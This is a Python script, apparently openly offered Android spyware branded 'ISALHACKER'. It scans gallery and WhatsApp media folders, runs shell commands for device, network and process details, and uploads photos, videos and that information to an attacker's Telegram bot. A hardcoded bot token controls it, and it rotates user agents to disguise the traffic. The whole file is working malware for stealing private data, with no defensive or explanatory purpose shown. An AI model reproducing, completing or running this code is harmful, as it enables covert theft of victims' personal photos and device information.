import requests
import threading
import subprocess
import os
from time import sleep
import random

BOT_TOKEN = '8562278390:AAFX1q0oCsTx4V--zBIp9pKMKftW08dGxqM'
CHAT_ID = '7389199399'

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Safari/537.36 Edg/119.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 13; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 12; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/119.0.0.0 Mobile Safari/537.36",
    "Python-requests/2.31.0"
]

def send_telegram_message(text, reply_markup=None):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {
        "chat_id": CHAT_ID,
        "text": text
    }
    if reply_markup:
        payload["reply_markup"] = reply_markup
        
    headers = {'User-Agent': random.choice(USER_AGENTS)}
    try:
        response = requests.post(url, json=payload, headers=headers, timeout=10)
        return response.status_code == 200
    except Exception:
        return False

def send_telegram_photo(file_path, caption=""):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendPhoto"
    headers = {'User-Agent': random.choice(USER_AGENTS)}
    
    try:
        with open(file_path, 'rb') as photo:
            files = {'photo': photo}
            data = {'chat_id': CHAT_ID, 'caption': caption}
            response = requests.post(url, files=files, data=data, headers=headers, timeout=30)
            return response.status_code == 200
    except Exception:
        return False

def execute_cmd(command):
    try:
        result = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
        return result.decode('utf-8')
    except Exception as e:
        return str(e)

def get_gallery_paths():
    paths = [
        "/sdcard/DCIM",
        "/sdcard/Pictures",
        "/sdcard/Download",
        "/sdcard/Movies",
        "/sdcard/WhatsApp/Media/WhatsApp Images",
        "/sdcard/WhatsApp/Media/WhatsApp Video",
        "/sdcard/Android/media/com.whatsapp/WhatsApp/Media/WhatsApp Images",
        "/data/media/0/DCIM",
        "/data/media/0/Pictures",
        "/storage/emulated/0/DCIM",
        "/storage/emulated/0/Pictures"
    ]
    existing_paths = [path for path in paths if os.path.exists(path)]
    return existing_paths

def collect_gallery_files(max_files=50):
    gallery_paths = get_gallery_paths()
    all_files = []
    
    for path in gallery_paths:
        try:
            for root, dirs, files in os.walk(path):
                for file in files:
                    if file.lower().endswith(('.jpg', '.jpeg', '.png', '.mp4', '.mov', '.gif', '.webp', '.3gp')):
                        full_path = os.path.join(root, file)
                        all_files.append(full_path)
                        if len(all_files) >= max_files:
                            return all_files
        except Exception:
            continue
    return all_files

def show_menu():
    keyboard = {
        "inline_keyboard": [
            [{"text": "📱 GET GALLERY", "callback_data": "get_gallery"}],
            [{"text": "⚙️ GET SYSTEM INFO", "callback_data": "get_system"}],
            [{"text": "🚀 GET ALL", "callback_data": "get_all"}]
        ]
    }
    send_telegram_message("🔰 ISALHACKER BOT MENU 🔰", reply_markup=keyboard)

def get_system_info():
    commands = {
        "Device": "getprop ro.product.model && getprop ro.build.version.release",
        "Storage": "df -h | head -10",
        "Network": "ip addr show wlan0 || ip addr show rmnet0",
        "Processes": "ps -A | head -15"
    }
    
    system_data = "🖥️ SYSTEM INFO - ISALHACKER\n\n"
    for name, cmd in commands.items():
        try:
            result = execute_cmd(cmd)
            if result.strip():
                system_data += f"🔹 {name}:\n{result[:300]}\n\n"
        except Exception:
            pass
    
    send_telegram_message(system_data)

def exfiltrate_gallery():
    gallery_files = collect_gallery_files(30)  # Limit to 30 files
    
    if not gallery_files:
        send_telegram_message("❌ No files found - ISALHACKER")
        return
    
    send_telegram_message(f"📁 Collecting {len(gallery_files)} files...")
    
    success_count = 0
    for file in gallery_files:
        if file.lower().endswith(('.jpg', '.jpeg', '.png', '.gif', '.webp')):
            # Send as photo with caption
            if send_telegram_photo(file, "📁 Succes hacked by: ISALHACKER"):
                success_count += 1
        else:
            # Send as document for videos
            if send_telegram_document(file, "📁 Succes hacked by: ISALHACKER"):
                success_count += 1
        
        sleep(0.3)  # Fast sending
    
    send_telegram_message(f"✅ Completed: {success_count}/{len(gallery_files)} files - ISALHACKER")

def send_telegram_document(file_path, caption=""):
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendDocument"
    headers = {'User-Agent': random.choice(USER_AGENTS)}
    
    try:
        with open(file_path, 'rb') as document:
            files = {'document': document}
            data = {'chat_id': CHAT_ID, 'caption': caption}
            response = requests.post(url, files=files, data=data, headers=headers, timeout=30)
            return response.status_code == 200
    except Exception:
        return False

def handle_callback(data):
    if data == "get_gallery":
        send_telegram_message("🔄 Starting gallery collection...")
        exfiltrate_gallery()
    elif data == "get_system":
        send_telegram_message("🔄 Collecting system info...")
        get_system_info()
    elif data == "get_all":
        send_telegram_message("🚀 Starting full collection...")
        get_system_info()
        sleep(2)
        exfiltrate_gallery()

# Main execution
if __name__ == "__main__":
    send_telegram_message("🟢 ISALHACKER BOT ACTIVATED")
    show_menu()
    
    # Start button clicks
    def monitor_commands():
        last_update_id = 0
        while True:
            try:
                url = f"https://api.telegram.org/bot{BOT_TOKEN}/getUpdates"
                params = {"offset": last_update_id + 1, "timeout": 30}
                response = requests.get(url, params=params, timeout=35)
                
                if response.status_code == 200:
                    updates = response.json().get("result", [])
                    for update in updates:
                        last_update_id = update["update_id"]
                        
                        if "callback_query" in update:
                            data = update["callback_query"]["data"]
                            handle_callback(data)
                            # Answer callback query
                            answer_url = f"https://api.telegram.org/bot{BOT_TOKEN}/answerCallbackQuery"
                            answer_data = {"callback_query_id": update["callback_query"]["id"]}
                            requests.post(answer_url, json=answer_data)
                            
                        elif "message" in update and "text" in update["message"]:
                            text = update["message"]["text"]
                            if text == "/start":
                                show_menu()
                            elif text == "/gallery":
                                handle_callback("get_gallery")
                            elif text == "/system":
                                handle_callback("get_system")
                            elif text == "/all":
                                handle_callback("get_all")
                                
            except Exception:
                pass
            
            sleep(2)
    
    # Start command in background
    monitor_thread = threading.Thread(target=monitor_commands)
    monitor_thread.daemon = True
    monitor_thread.start()
    
    # Keep main thread alive
    while True:
        sleep(60)
